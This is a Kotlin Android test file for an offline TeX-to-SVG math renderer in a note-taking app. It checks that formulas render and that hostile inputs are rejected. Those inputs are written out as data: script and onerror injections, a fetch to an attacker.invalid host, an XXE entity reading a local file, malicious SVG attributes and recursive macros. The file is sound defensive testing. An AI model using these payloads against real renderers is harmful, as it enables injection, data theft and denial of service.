package com.andyvale.notetaking.engine.text

import android.graphics.Bitmap
import android.graphics.Canvas
import android.graphics.Color
import android.graphics.Paint
import android.graphics.pdf.PdfDocument
import androidx.test.core.app.ApplicationProvider
import java.io.File
import kotlin.math.ceil
import org.junit.After
import org.junit.Assert.*
import org.junit.Test

/** Synthetic-only gate: no production repository, note, clipboard or external document access. */
class OfflineMathProofTest {
    private val context=ApplicationProvider.getApplicationContext<android.content.Context>()
    @After fun close() { OfflineMathBackend.close() }
    @Test fun packagedMathProducesValidatedNativeVectorsAndPdf() {
        val source=listOf("x^2+1","\\frac{a+b}{c}","\\sqrt{x^2+y^2}","\\sum_{n=1}^{\\infty} \\frac{1}{n^2}",
            "\\begin{pmatrix}a&b\\\\c&d\\end{pmatrix}","\\int_0^1 x dx","\\text{area}=\\pi r^2","\\overline{AB}")
        val directory=File(context.cacheDir,"math-proof").apply { mkdirs() }
        val pdf=PdfDocument();val paint=Paint(Paint.ANTI_ALIAS_FLAG).apply { color=Color.BLACK }
        val typesetter=TextTypesetter(context)
        val before=OfflineMathBackend.blockedRequests(context)
        try {
            source.forEachIndexed { index,body ->
                val svg=try { OfflineMathBackend.render(context,body,true) } catch(error:IllegalArgumentException) {
                    throw AssertionError("Offline runtime startup: "+"private worker",error)
                }
                File(directory,"formula-$index.svg").writeText(svg)
                val formula=try { FormulaSvg.parse(svg) } catch(error:IllegalArgumentException) { throw AssertionError("Vector rejection: "+FormulaSvg.lastRejection,error) }
                assertTrue(formula.widthEm>0);assertTrue(formula.heightEm>0)
                File(directory,"formula-$index.svg").writeText(svg)
                val bitmap=Bitmap.createBitmap(ceil(formula.widthEm*32).toInt()+40,ceil(formula.heightEm*32).toInt()+40,Bitmap.Config.ARGB_8888)
                bitmap.eraseColor(Color.WHITE);formula.draw(Canvas(bitmap),20f,20f,32f,paint)
                var colored=0
                for(y in 0 until bitmap.height)for(x in 0 until bitmap.width)if(bitmap.getPixel(x,y)!=Color.WHITE)colored++
                assertTrue("Formula vectors must render nonempty pixels",colored>20)
                File(directory,"native-$index.png").outputStream().use { bitmap.compress(Bitmap.CompressFormat.PNG,100,it) };bitmap.recycle()
                val page=pdf.startPage(PdfDocument.PageInfo.Builder(595,842,index+1).create())
                typesetter.prepare("Offline math proof ${index+1}",com.andyvale.notetaking.core.document.TextStyle()).draw(page.canvas)
                formula.draw(page.canvas,36f,64f,32f,paint);pdf.finishPage(page)
            }
            File(directory,"vectors.pdf").outputStream().use(pdf::writeTo)
        } finally { pdf.close() }
        assertEquals("No runtime assets or network resources may be requested",before,OfflineMathBackend.blockedRequests(context))
        assertFalse(OfflineMathBackend.injectionProbe(context))
        assertNotEquals("Math WebView must not be hosted in the editor process",android.os.Process.myPid(),OfflineMathBackend.workerPid(context))
    }
    @Test fun adversarialSourceCannotExecuteOrRequestResourcesAndLimitsAreEnforced() {
        val before=OfflineMathBackend.blockedRequests(context)
        val prohibited=listOf("\\require{html}\\href{javascript:alert(1)}{x}","\\href{https://attacker.invalid/track}{x}",
            "\\includegraphics{file:///private-sentinel}","\\input{content://private-sentinel}","\\def\\x{\\x}\\x",
            "\\newcommand{\\x}{\\x}\\x","\\style{background:url(https://attacker.invalid)}{x}","\\class{injection}{x}")
        for(source in prohibited) {
            try { OfflineMathBackend.render(context,source,false);fail("Unsafe or unavailable TeX capability accepted") }
            catch(_:IllegalArgumentException) { }
        }
        for(source in listOf("</script><script>globalThis.__noteInjection=true</script>",
            "');globalThis.__noteInjection=true;fetch('https://attacker.invalid/track');//", "<img src=x onerror=globalThis.__noteInjection=true>")) {
            try { FormulaSvg.parse(OfflineMathBackend.render(context,source,false)) } catch(_:IllegalArgumentException) { }
            assertFalse(OfflineMathBackend.injectionProbe(context))
        }
        for(source in listOf("x".repeat(8193),"{".repeat(65)+"x"+"}".repeat(65),"\\rule{1000000em}{1000000em}")) {
            val start=System.nanoTime()
            try { FormulaSvg.parse(OfflineMathBackend.render(context,source,false));fail("Unbounded formula accepted") }
            catch(_:IllegalArgumentException) { }
            assertTrue("Limit rejection must be bounded",System.nanoTime()-start<5_000_000_000L)
        }
        assertEquals(before,OfflineMathBackend.blockedRequests(context))
        assertFalse(OfflineMathBackend.injectionProbe(context))
        assertTrue(FormulaSvg.parse(OfflineMathBackend.render(context,"a+b",false)).widthEm>0)
    }
    @Test fun vectorValidatorRejectsActiveXmlReferencesStylesAndUnboundedGeometry() {
        val valid=OfflineMathBackend.render(context,"x+1",false)
        assertTrue(FormulaSvg.parse(valid).widthEm>0)
        val malicious=listOf("<!DOCTYPE svg [<!ENTITY secret SYSTEM 'file:///private-sentinel'>]>"+valid,
            valid.replace("<g ","<g onload=\"alert(1)\" ",false),
            valid.replace("<g ","<g href=\"https://attacker.invalid\" ",false),
            valid.replace("<g ","<g style=\"background:url(https://attacker.invalid)\" ",false),
            valid.replace("<g ","<foreignObject ",false),valid.replace("viewBox=\"0 ","viewBox=\"1e999 ",false),
            valid.replace("<g ","<image src=\"content://private-sentinel\" ",false),
            "<svg xmlns=\"http://www.w3.org/2000/svg\" viewBox=\"0 0 1 1\" width=\"1ex\" height=\"1ex\"><g transform=\"scale(1000000)\"><g transform=\"scale(1000000)\"><path d=\"M0 0L1 1\"/></g></g></svg>")
        for(svg in malicious) {
            try { FormulaSvg.parse(svg);fail("Unsafe SVG accepted") } catch(_:IllegalArgumentException) { }
        }
    }
}
